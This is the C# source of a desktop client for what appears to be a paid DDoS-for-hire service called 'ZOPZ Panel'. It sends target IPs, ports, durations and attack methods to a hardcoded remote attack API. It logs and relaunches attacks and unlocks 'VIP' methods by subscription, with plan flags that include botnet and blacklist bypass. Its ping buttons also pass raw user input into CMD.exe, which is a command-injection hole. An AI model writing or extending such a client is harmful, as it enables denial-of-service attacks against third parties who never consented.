using System;
using System.Collections.Generic;
using System.Collections.ObjectModel;
using System.Diagnostics;
using System.IO;
using System.Linq;
using System.Net.Http;
using System.Text;
using System.Text.Json;
using System.Text.Json.Serialization;
using System.Threading.Tasks;
using System.Windows;
using System.Windows.Controls;
using System.Windows.Input;

namespace ZOPZ_Panel
{
    /// <summary>
    /// Interaction logic for AttackHubView.xaml
    /// </summary>
    public partial class AttackHubView : UserControl
    {
        private readonly HttpClient _httpClient;
        private readonly ObservableCollection<AttackLogEntry> _attackLogs;
        private readonly string _logsFilePath;
        private List<MethodInfo> _allMethods = new List<MethodInfo>();
        private bool _userHasVip = false;

        public AttackHubView()
        {
            InitializeComponent();
            _httpClient = new HttpClient();
            _httpClient.Timeout = TimeSpan.FromSeconds(30);
            _attackLogs = new ObservableCollection<AttackLogEntry>();
            AttackLogDataGrid.ItemsSource = _attackLogs;

            // Set logs file path in AppData
            var appDataPath = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
            var appFolder = Path.Combine(appDataPath, "ZOPZ Panel");
            Directory.CreateDirectory(appFolder);
            _logsFilePath = Path.Combine(appFolder, "attack_logs.json");

            // Load existing logs
            LoadLogsFromJson();

            // Load methods from API
            Loaded += AttackHubView_Loaded;
            
        }

        private async void AttackHubView_Loaded(object sender, RoutedEventArgs e)
        {
            await LoadPlanStats(); // Load VIP status first
            await LoadMethodsFromApi();
        }

        private async Task LoadMethodsFromApi()
        {
            try
            {
                var response = await _httpClient.GetAsync("http://45.156.87.169:8043/api/methods");
                if (response.IsSuccessStatusCode)
                {
                    var jsonContent = await response.Content.ReadAsStringAsync();
                    var options = new JsonSerializerOptions
                    {
                        PropertyNameCaseInsensitive = true
                    };
                    var apiResponse = JsonSerializer.Deserialize<MethodsApiResponse>(jsonContent, options);

                    if (apiResponse?.Success == true && apiResponse.Methods != null)
                    {
                        // Filter out "stopall" and store all methods
                        _allMethods = apiResponse.Methods
                            .Where(m => !m.Name.Equals("stopall", StringComparison.OrdinalIgnoreCase))
                            .ToList();

                        // Update method count (excluding stopall)
                        if (MethodCountTextBlock != null)
                        {
                            MethodCountTextBlock.Text = _allMethods.Count.ToString();
                        }

                        // Update filter ComboBox state (in case VIP status was loaded before methods)
                        await Application.Current.Dispatcher.InvokeAsync(() =>
                        {
                            UpdateFilterComboBoxState();
                            // Populate methods based on current filter
                            PopulateMethods();
                        });
                    }
                }
            }
            catch (Exception ex)
            {
                // Fallback to default methods if API fails
                System.Diagnostics.Debug.WriteLine($"Error loading methods: {ex.Message}");
                _allMethods.Clear();
                MethodComboBox.Items.Clear();
                MethodComboBox.Items.Add(new ComboBoxItem { Content = "UDP" });
                if (MethodComboBox.Items.Count > 0)
                {
                    MethodComboBox.SelectedIndex = 0;
                }
            }
        }

        private void PopulateMethods()
        {
            if (_allMethods == null || _allMethods.Count == 0)
                return;

            MethodComboBox.Items.Clear();

            // Get filter selection
            string filter = "All";
            if (MethodFilterComboBox != null && MethodFilterComboBox.SelectedItem is ComboBoxItem selectedFilter)
            {
                filter = selectedFilter.Content?.ToString() ?? "All";
            }

            // Filter methods based on selection
            var methodsToShow = _allMethods.AsEnumerable();

            if (filter == "Basic")
            {
                methodsToShow = methodsToShow.Where(m => !m.Vip);
            }
            else if (filter == "VIP")
            {
                methodsToShow = methodsToShow.Where(m => m.Vip);
            }

            // If user doesn't have VIP, filter out VIP methods
            if (!_userHasVip)
            {
                methodsToShow = methodsToShow.Where(m => !m.Vip);
            }

            // Sort: non-VIP first, then VIP
            var sortedMethods = methodsToShow
                .OrderBy(m => m.Vip) // false (non-VIP) comes before true (VIP)
                .ThenBy(m => m.Name)
                .ToList();

            // Add methods to ComboBox with formatting
            foreach (var method in sortedMethods)
            {
                var displayName = method.Name.ToUpper();
                if (method.Vip)
                {
                    displayName += " (VIP)";
                }

                var item = new ComboBoxItem
                {
                    Content = displayName,
                    Tag = method,
                    IsEnabled = _userHasVip || !method.Vip // Disable VIP methods if user doesn't have VIP
                };
                MethodComboBox.Items.Add(item);
            }

            // Select first item if available
            if (MethodComboBox.Items.Count > 0)
            {
                MethodComboBox.SelectedIndex = 0;
            }
        }

        private void LoadLogsFromJson()
        {
            try
            {
                if (File.Exists(_logsFilePath))
                {
                    var jsonContent = File.ReadAllText(_logsFilePath);
                    var options = new JsonSerializerOptions
                    {
                        PropertyNameCaseInsensitive = true,
                        NumberHandling = JsonNumberHandling.AllowReadingFromString // Allow reading int from string for backward compatibility
                    };
                    
                    // Try to deserialize as-is first
                    var logs = JsonSerializer.Deserialize<List<AttackLogEntry>>(jsonContent, options);
                    
                    if (logs != null && logs.Count > 0)
                    {
                        // Handle backward compatibility: if Time is 0 (default), try to parse from JSON element
                        var jsonDoc = JsonDocument.Parse(jsonContent);
                        foreach (var log in logs)
                        {
                            // If Time is 0, it might be a string in the JSON, try to find and parse it
                            if (log.Time == 0)
                            {
                                var logElement = jsonDoc.RootElement.EnumerateArray()
                                    .FirstOrDefault(e => e.TryGetProperty("IpAddress", out var ip) && ip.GetString() == log.IpAddress);
                                
                                if (logElement.TryGetProperty("Time", out var timeProp))
                                {
                                    if (timeProp.ValueKind == JsonValueKind.String && int.TryParse(timeProp.GetString(), out int parsedTime))
                                    {
                                        log.Time = parsedTime;
                                    }
                                    else if (timeProp.ValueKind == JsonValueKind.Number)
                                    {
                                        log.Time = timeProp.GetInt32();
                                    }
                                }
                            }
                            _attackLogs.Add(log);
                        }
                        return; // Logs loaded successfully
                    }
                }
                SaveLogsToJson(); // Save the sample entry
            }
            catch (Exception ex)
            {
                System.Diagnostics.Debug.WriteLine($"Error loading logs: {ex.Message}");
                
                // Add sample entry even on error
                try
                {
                    var sampleLog = new AttackLogEntry
                    {
                        IpAddress = "192.168.1.100",
                        Port = "80",
                        Time = 30, // Int32 value
                        Date = DateTime.Now.ToString("yyyy-MM-dd"),
                        Method = "UDP",
                        DateTimeSent = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss")
                    };
                    _attackLogs.Add(sampleLog);
                }
                catch
                {
                    // Ignore errors adding sample
                }
            }
        }

        private void SaveLogsToJson()
        {
            try
            {
                var logsList = new List<AttackLogEntry>(_attackLogs);
                var options = new JsonSerializerOptions
                {
                    WriteIndented = true
                };
                var jsonContent = JsonSerializer.Serialize(logsList, options);
                File.WriteAllText(_logsFilePath, jsonContent);
            }
                   catch (Exception ex)
                   {
                       // Silently fail - logs are not critical
                       System.Diagnostics.Debug.WriteLine($"Error saving logs: {ex.Message}");
                   }
        }

        private async void LaunchAttackButton_Click(object sender, RoutedEventArgs e)
        {
            try
            {
                LaunchAttackButton.IsEnabled = false;
                LaunchAttackButton.Content = "Launching...";

                // Load settings
                var settings = SettingsView.LoadSettings();
                if (string.IsNullOrWhiteSpace(settings.Username) || string.IsNullOrWhiteSpace(settings.Password))
                {
                    ShowNotification("Please configure your username and password in Settings first.", NotificationType.Warning);
                    LaunchAttackButton.IsEnabled = true;
                    LaunchAttackButton.Content = "Launch Attack";
                    return;
                }

                var ipAddress = IpAddressTextBox.Text;
                var port = PortTextBox.Text;
                
                // Parse Time as Int32
                if (!int.TryParse(TimeTextBox.Text, out int time) || time <= 0)
                {
                    ShowNotification("Please enter a valid Time value (positive integer)", NotificationType.Warning);
                    LaunchAttackButton.IsEnabled = true;
                    LaunchAttackButton.Content = "Launch Attack";
                    return;
                }
                
                // Extract method name (remove "(VIP)" suffix if present)
                var method = string.Empty;
                if (MethodComboBox.SelectedItem is ComboBoxItem selectedMethod)
                {
                    var content = selectedMethod.Content?.ToString() ?? string.Empty;
                    // Remove "(VIP)" suffix if present
                    method = content.Replace(" (VIP)", "", StringComparison.OrdinalIgnoreCase)
                                   .Trim()
                                   .ToLower();
                }

                if (string.IsNullOrWhiteSpace(ipAddress))
                {
                    ShowNotification("Please enter an IP Address", NotificationType.Warning);
                    LaunchAttackButton.IsEnabled = true;
                    LaunchAttackButton.Content = "Launch Attack";
                    return;
                }

                if (string.IsNullOrWhiteSpace(method))
                {
                    ShowNotification("Please select a Method", NotificationType.Warning);
                    LaunchAttackButton.IsEnabled = true;
                    LaunchAttackButton.Content = "Launch Attack";
                    return;
                }

                // Build API URL with query parameters
                var apiUrl = $"http://45.156.87.169:8043/api/attack?username={Uri.EscapeDataString(settings.Username)}&password={Uri.EscapeDataString(settings.Password)}&host={Uri.EscapeDataString(ipAddress)}&port={Uri.EscapeDataString(port)}&time={time}&method={Uri.EscapeDataString(method)}";
                
                // Execute attack with proper error handling
                var (success, errorMessage) = await ExecuteAttack(apiUrl);
                
                if (success)
                {
                    // Only add to logs if attack was successful
                    var logEntry = new AttackLogEntry
                    {
                        IpAddress = ipAddress,
                        Port = port,
                        Time = time, // Already parsed as int
                        Date = DateTime.Now.ToString("yyyy-MM-dd"),
                        Method = method.ToUpper(),
                        DateTimeSent = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss")
                    };

                    _attackLogs.Insert(0, logEntry);
                    SaveLogsToJson();
                    
                    ShowNotification($"Attack launched successfully: {ipAddress}", NotificationType.Success);
                }
                else
                {
                    // Show specific error message
                    ShowNotification(errorMessage, NotificationType.Error);
                }
            }
            catch (Exception ex)
            {
                ShowNotification($"An error occurred: {ex.Message}", NotificationType.Error);
            }
            finally
            {
                LaunchAttackButton.IsEnabled = true;
                LaunchAttackButton.Content = "Launch Attack";
            }
        }


        private async void RestartAttackButton_Click(object sender, RoutedEventArgs e)
        {
            try
            {
                if (sender is Button button && button.Tag is AttackLogEntry logEntry)
                {
                    // Show restarting notification
                    ShowNotification($"Restarting attack on {logEntry.IpAddress}...", NotificationType.Info);
                    
                    // Populate the form with the log entry data
                    IpAddressTextBox.Text = logEntry.IpAddress;
                    PortTextBox.Text = logEntry.Port;
                    TimeTextBox.Text = logEntry.Time.ToString(); // Convert int to string for display
                    
                    // Select the method in the combobox (handle both with and without "(VIP)" suffix)
                    foreach (ComboBoxItem item in MethodComboBox.Items)
                    {
                        var content = item.Content?.ToString() ?? string.Empty;
                        var methodName = content.Replace(" (VIP)", "", StringComparison.OrdinalIgnoreCase).Trim();
                        if (methodName.Equals(logEntry.Method, StringComparison.OrdinalIgnoreCase))
                        {
                            MethodComboBox.SelectedItem = item;
                            break;
                        }
                    }
                    
                    // Launch the attack with proper error handling
                    await LaunchAttackFromLog(logEntry);
                }
                else
                {
                    ShowNotification("Unable to restart attack. Invalid log entry.", NotificationType.Error);
                }
            }
            catch (Exception ex)
            {
                ShowNotification($"Error restarting attack: {ex.Message}", NotificationType.Error);
            }
        }

        private async Task LaunchAttackFromLog(AttackLogEntry logEntry)
        {
            try
            {
                var settings = SettingsView.LoadSettings();
                
                if (string.IsNullOrWhiteSpace(settings.Username) || string.IsNullOrWhiteSpace(settings.Password))
                {
                    ShowNotification("Please configure your username and password in Settings first.", NotificationType.Warning);
                    return;
                }

                // Validate log entry data
                if (string.IsNullOrWhiteSpace(logEntry.IpAddress))
                {
                    ShowNotification("Invalid log entry: IP address is missing.", NotificationType.Error);
                    return;
                }

                if (logEntry.Time <= 0)
                {
                    ShowNotification("Invalid log entry: Time value is invalid.", NotificationType.Error);
                    return;
                }

                if (string.IsNullOrWhiteSpace(logEntry.Method))
                {
                    ShowNotification("Invalid log entry: Method is missing.", NotificationType.Error);
                    return;
                }

                // Build API URL with query parameters
                var apiUrl = $"http://45.156.87.169:8043/api/attack?username={Uri.EscapeDataString(settings.Username)}&password={Uri.EscapeDataString(settings.Password)}&host={Uri.EscapeDataString(logEntry.IpAddress)}&port={Uri.EscapeDataString(logEntry.Port)}&time={logEntry.Time}&method={Uri.EscapeDataString(logEntry.Method.ToLower())}";
                
                // Execute attack with proper error handling
                var (success, errorMessage) = await ExecuteAttack(apiUrl);
                
                if (success)
                {
                    // Only add to logs if attack was successful
                    var newLogEntry = new AttackLogEntry
                    {
                        IpAddress = logEntry.IpAddress,
                        Port = logEntry.Port,
                        Time = logEntry.Time, // Already int
                        Date = DateTime.Now.ToString("yyyy-MM-dd"),
                        Method = logEntry.Method.ToUpper(),
                        DateTimeSent = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss")
                    };

                    _attackLogs.Insert(0, newLogEntry);
                    SaveLogsToJson();
                    
                    ShowNotification($"Attack restarted successfully: {logEntry.IpAddress}", NotificationType.Success);
                }
                else
                {
                    // Show specific error message with context
                    ShowNotification($"Failed to restart attack: {errorMessage}", NotificationType.Error);
                }
            }
            catch (Exception ex)
            {
                ShowNotification($"Error restarting attack: {ex.Message}", NotificationType.Error);
            }
        }

        private void DeleteAllLogsButton_Click(object sender, RoutedEventArgs e)
        {
            try
            {
                if (_attackLogs.Count == 0)
                {
                    ShowNotification("No logs to delete", NotificationType.Info);
                    return;
                }

                // Show confirmation dialog
                var result = MessageBox.Show(
                    $"Are you sure you want to delete all {_attackLogs.Count} log entries?",
                    "Delete All Logs",
                    MessageBoxButton.YesNo,
                    MessageBoxImage.Warning);

                if (result == MessageBoxResult.Yes)
                {
                    _attackLogs.Clear();
                    SaveLogsToJson();
                    ShowNotification("All logs deleted", NotificationType.Success);
                }
            }
            catch (Exception ex)
            {
                ShowNotification($"Error deleting logs: {ex.Message}", NotificationType.Error);
            }
        }

        public async Task RefreshPlanStats()
        {
            await LoadPlanStats();
        }

        private async Task LoadPlanStats()
        {
            try
            {
                var settings = SettingsView.LoadSettings();
                if (string.IsNullOrWhiteSpace(settings.Username) || string.IsNullOrWhiteSpace(settings.Password))
                {
                    // Don't show error, just leave stats as "-"
                    return;
                }

                var apiUrl = $"http://45.156.87.169:8043/plan?username={Uri.EscapeDataString(settings.Username)}&password={Uri.EscapeDataString(settings.Password)}";
                var response = await _httpClient.GetAsync(apiUrl);
                
                if (response.IsSuccessStatusCode)
                {
                    var jsonContent = await response.Content.ReadAsStringAsync();
                    var options = new JsonSerializerOptions
                    {
                        PropertyNameCaseInsensitive = true
                    };
                    var apiResponse = JsonSerializer.Deserialize<PlanApiResponse>(jsonContent, options);

                    if (apiResponse?.Success == true && apiResponse.Data != null)
                    {
                        // Store VIP status
                        _userHasVip = apiResponse.Data.Vip;

                        // Update UI on UI thread - only Max Time, Concurrents, and VIP
                        await Application.Current.Dispatcher.InvokeAsync(() =>
                        {
                            if (PlanMaxTimeTextBlock != null)
                                PlanMaxTimeTextBlock.Text = apiResponse.Data.MaxTime.ToString();
                            
                            if (PlanConcurrentsTextBlock != null)
                                PlanConcurrentsTextBlock.Text = apiResponse.Data.Concurrents.ToString();
                            
                            if (PlanVipTextBlock != null)
                                PlanVipTextBlock.Text = apiResponse.Data.Vip ? "Yes" : "No";

                            // Update filter ComboBox VIP option state
                            UpdateFilterComboBoxState();

                            // Refresh methods list with VIP status
                            PopulateMethods();
                        });
                    }
                }
            }
            catch (Exception ex)
            {
                System.Diagnostics.Debug.WriteLine($"Error loading plan stats: {ex.Message}");
            }
        }

        private void ShowNotification(string message, NotificationType type = NotificationType.Info)
        {
            if (Application.Current.MainWindow is MainWindow mainWindow)
            {
                mainWindow.ShowNotification(message, type);
            }
        }

        private void IcmpPingButton_Click(object sender, RoutedEventArgs e)
        {
            try
            {
                var ipAddress = IpAddressTextBox.Text;
                
                if (string.IsNullOrWhiteSpace(ipAddress))
                {
                    ShowNotification("Please enter an IP Address", NotificationType.Warning);
                    return;
                }

                // Execute ping command through CMD.exe: CMD.exe /k ping {ip} -t
                Process.Start("CMD.exe", "/k ping " + ipAddress + " -t");
                ShowNotification("ICMP Ping started in new window", NotificationType.Success);
            }
            catch (Exception ex)
            {
                ShowNotification($"ICMP Ping error: {ex.Message}", NotificationType.Error);
            }
        }

        private void TcpPingButton_Click(object sender, RoutedEventArgs e)
        {
            try
            {
                var ipAddress = IpAddressTextBox.Text;
                var port = PortTextBox.Text;
                
                if (string.IsNullOrWhiteSpace(ipAddress) || string.IsNullOrWhiteSpace(port))
                {
                    ShowNotification("Please enter both IP Address and Port", NotificationType.Warning);
                    return;
                }

                // Execute paping command through CMD.exe: CMD.exe /C paping {ip} -p {port}
                string arguments = string.Concat(new string[]
                {
                    "/C paping ",
                    ipAddress,
                    " -p ",
                    port,
                    " "
                });
                
                Process.Start("CMD.EXE", arguments);
                ShowNotification("TCP Ping (paping) started in new window", NotificationType.Success);
            }
            catch (Exception ex)
            {
                ShowNotification($"TCP Ping (paping) error: {ex.Message}. Make sure paping is installed and in PATH.", NotificationType.Error);
            }
        }

        private void UpdateFilterComboBoxState()
        {
            if (MethodFilterComboBox == null)
                return;

            // Find and update VIP filter option
            foreach (ComboBoxItem item in MethodFilterComboBox.Items)
            {
                if (item.Content?.ToString() == "VIP")
                {
                    item.IsEnabled = _userHasVip;
                    // If VIP filter is selected but user doesn't have VIP, switch to "All"
                    if (!_userHasVip && MethodFilterComboBox.SelectedItem == item)
                    {
                        MethodFilterComboBox.SelectedItem = MethodFilterComboBox.Items.Cast<ComboBoxItem>()
                            .FirstOrDefault(i => i.Content?.ToString() == "All");
                    }
                    break;
                }
            }
        }

        private void MethodFilterComboBox_SelectionChanged(object sender, SelectionChangedEventArgs e)
        {
            // If user selected VIP but doesn't have VIP access, prevent selection
            if (MethodFilterComboBox.SelectedItem is ComboBoxItem selectedItem)
            {
                if (selectedItem.Content?.ToString() == "VIP" && !_userHasVip)
                {
                    // Revert to previous selection or "All"
                    MethodFilterComboBox.SelectedItem = MethodFilterComboBox.Items.Cast<ComboBoxItem>()
                        .FirstOrDefault(i => i.Content?.ToString() == "All");
                    return;
                }
            }

            // Refresh methods list when filter changes
            PopulateMethods();
        }

        private async Task<(bool Success, string ErrorMessage)> ExecuteAttack(string apiUrl)
        {
            try
            {
                var response = await _httpClient.GetAsync(apiUrl);
                var responseContent = await response.Content.ReadAsStringAsync();

                // Try to parse JSON response
                try
                {
                    var options = new JsonSerializerOptions
                    {
                        PropertyNameCaseInsensitive = true
                    };
                    var apiResponse = JsonSerializer.Deserialize<AttackApiResponse>(responseContent, options);

                    if (apiResponse != null)
                    {
                        if (apiResponse.Success)
                        {
                            return (true, string.Empty);
                        }
                        else
                        {
                            // Extract error message from API response
                            var errorMsg = !string.IsNullOrWhiteSpace(apiResponse.Error) 
                                ? apiResponse.Error 
                                : (!string.IsNullOrWhiteSpace(apiResponse.Message) 
                                    ? apiResponse.Message 
                                    : "Attack failed");
                            
                            // Format common error messages
                            errorMsg = FormatErrorMessage(errorMsg);
                            return (false, errorMsg);
                        }
                    }
                }
                catch (JsonException)
                {
                    // If JSON parsing fails, treat response as plain text
                    if (response.IsSuccessStatusCode)
                    {
                        // Check if response content indicates success
                        if (responseContent.Contains("success", StringComparison.OrdinalIgnoreCase) ||
                            responseContent.Contains("attack", StringComparison.OrdinalIgnoreCase))
                        {
                            return (true, string.Empty);
                        }
                    }
                }

                // Handle HTTP status codes
                if (response.IsSuccessStatusCode)
                {
                    return (true, string.Empty);
                }
                else
                {
                    var errorMsg = GetErrorMessageFromStatusCode(response.StatusCode, responseContent);
                    return (false, errorMsg);
                }
            }
            catch (HttpRequestException ex)
            {
                return (false, $"Network error: {ex.Message}. Please check your internet connection.");
            }
            catch (TaskCanceledException)
            {
                return (false, "Request timeout. The server may be slow or unreachable.");
            }
            catch (Exception ex)
            {
                return (false, $"Unexpected error: {ex.Message}");
            }
        }

        private string FormatErrorMessage(string errorMessage)
        {
            if (string.IsNullOrWhiteSpace(errorMessage))
                return "Attack failed";

            var lowerError = errorMessage.ToLower();

            // Common error patterns
            if (lowerError.Contains("slot") || lowerError.Contains("concurrent"))
            {
                return "No available slots. All concurrent attack slots are in use.";
            }
            else if (lowerError.Contains("invalid") && lowerError.Contains("credential"))
            {
                return "Invalid credentials. Please check your username and password in Settings.";
            }
            else if (lowerError.Contains("expired") || lowerError.Contains("expiry"))
            {
                return "Account expired. Please renew your subscription.";
            }
            else if (lowerError.Contains("time") && (lowerError.Contains("exceed") || lowerError.Contains("max")))
            {
                return "Time exceeded. The requested time exceeds your plan's maximum time limit.";
            }
            else if (lowerError.Contains("method") && (lowerError.Contains("invalid") || lowerError.Contains("not found")))
            {
                return "Invalid method. The selected attack method is not available.";
            }
            else if (lowerError.Contains("vip") || lowerError.Contains("premium"))
            {
                return "VIP method. This method requires a VIP subscription.";
            }
            else if (lowerError.Contains("rate limit") || lowerError.Contains("too many"))
            {
                return "Rate limit exceeded. Please wait before launching another attack.";
            }
            else if (lowerError.Contains("banned") || lowerError.Contains("blacklist"))
            {
                return "Target is banned or blacklisted. Cannot launch attack on this target.";
            }

            // Return formatted error message
            return errorMessage.Trim();
        }

        private string GetErrorMessageFromStatusCode(System.Net.HttpStatusCode statusCode, string responseContent)
        {
            switch (statusCode)
            {
                case System.Net.HttpStatusCode.Unauthorized:
                    return "Unauthorized. Please check your credentials in Settings.";
                case System.Net.HttpStatusCode.Forbidden:
                    return "Access forbidden. Your account may not have permission for this action.";
                case System.Net.HttpStatusCode.NotFound:
                    return "API endpoint not found. Please contact support.";
                case System.Net.HttpStatusCode.TooManyRequests:
                    return "Too many requests. Please wait before trying again.";
                case System.Net.HttpStatusCode.InternalServerError:
                    return "Server error. The server encountered an internal error. Please try again later.";
                case System.Net.HttpStatusCode.BadGateway:
                case System.Net.HttpStatusCode.ServiceUnavailable:
                case System.Net.HttpStatusCode.GatewayTimeout:
                    return "Service unavailable. The server is temporarily unavailable. Please try again later.";
                default:
                    // Try to extract error from response content
                    if (!string.IsNullOrWhiteSpace(responseContent))
                    {
                        try
                        {
                            var options = new JsonSerializerOptions { PropertyNameCaseInsensitive = true };
                            var apiResponse = JsonSerializer.Deserialize<AttackApiResponse>(responseContent, options);
                            if (apiResponse != null && !string.IsNullOrWhiteSpace(apiResponse.Error))
                            {
                                return FormatErrorMessage(apiResponse.Error);
                            }
                            if (apiResponse != null && !string.IsNullOrWhiteSpace(apiResponse.Message))
                            {
                                return FormatErrorMessage(apiResponse.Message);
                            }
                        }
                        catch
                        {
                            // If parsing fails, return generic message
                        }
                    }
                    return $"Attack failed with status code: {(int)statusCode}";
            }
        }
    }

    // API Response Models
    public class MethodsApiResponse
    {
        [JsonPropertyName("success")]
        public bool Success { get; set; }

        [JsonPropertyName("methods")]
        public List<MethodInfo> Methods { get; set; } = new();
    }

    public class MethodInfo
    {
        [JsonPropertyName("name")]
        public string Name { get; set; } = string.Empty;

        [JsonPropertyName("vip")]
        public bool Vip { get; set; }
    }

    // Attack API Response Models
    public class AttackApiResponse
    {
        [JsonPropertyName("success")]
        public bool Success { get; set; }

        [JsonPropertyName("message")]
        public string Message { get; set; } = string.Empty;

        [JsonPropertyName("error")]
        public string Error { get; set; } = string.Empty;
    }

    // Plan API Response Models
    public class PlanApiResponse
    {
        [JsonPropertyName("success")]
        public bool Success { get; set; }

        [JsonPropertyName("data")]
        public PlanData Data { get; set; } = new();
    }

    public class PlanData
    {
        [JsonPropertyName("username")]
        public string Username { get; set; } = string.Empty;

        [JsonPropertyName("expiry")]
        public string Expiry { get; set; } = string.Empty;

        [JsonPropertyName("maxTime")]
        public int MaxTime { get; set; }

        [JsonPropertyName("concurrents")]
        public int Concurrents { get; set; }

        [JsonPropertyName("vip")]
        public bool Vip { get; set; }

        [JsonPropertyName("admin")]
        public bool Admin { get; set; }

        [JsonPropertyName("reseller")]
        public bool Reseller { get; set; }

        [JsonPropertyName("api")]
        public bool Api { get; set; }

        [JsonPropertyName("spambypass")]
        public bool Spambypass { get; set; }

        [JsonPropertyName("blacklistbypass")]
        public bool Blacklistbypass { get; set; }

        [JsonPropertyName("homeholder")]
        public bool Homeholder { get; set; }

        [JsonPropertyName("botnet")]
        public bool Botnet { get; set; }

        [JsonPropertyName("selectedTheme")]
        public string SelectedTheme { get; set; } = string.Empty;
    }
}
